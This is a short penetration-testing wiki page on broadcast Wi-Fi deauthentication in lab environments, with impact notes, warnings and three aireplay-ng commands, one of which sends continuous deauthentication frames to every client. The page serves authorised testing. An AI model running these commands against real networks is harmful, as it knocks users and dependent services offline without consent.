---
description: Document the impact of broadcast deauthentication in lab environments.
icon: tower-broadcast
---

# Global Deauthentication Attack - Broadcast MAC Address

Broadcast deauthentication frames can affect every client on an access point. This behavior has a high operational impact.

### Impact

A broadcast test can disconnect several devices at once. It can also affect services that depend on the wireless network.

### Responsible use

Run these tests in an isolated lab only. Define a maintenance window and recovery mechanism before starting.

### Lab commands

Send a limited broadcast deauthentication test:

```bash
aireplay-ng --deauth 10 -e WIFI -c FF:FF:FF:FF:FF:FF wlan0mon
```

You can also omit the client parameter to use broadcast mode:

```bash
aireplay-ng --deauth 10 -e WIFI wlan0mon
```

Use `0` only for a controlled test that requires continuous frames:

```bash
aireplay-ng --deauth 0 -e WIFI -c FF:FF:FF:FF:FF:FF wlan0mon
```

{% hint style="danger" %}
Do not use broadcast deauthentication on production networks. It can cause widespread denial of service.
{% endhint %}

### Recommended evidence

Document the scope, duration, and test clients. Also record connectivity recovery and any observed protections.

<figure><img src="../../.gitbook/assets/{BBAB37B8-6C26-4CEF-8285-8E9687546B57}.png" alt=""><figcaption></figcaption></figure>
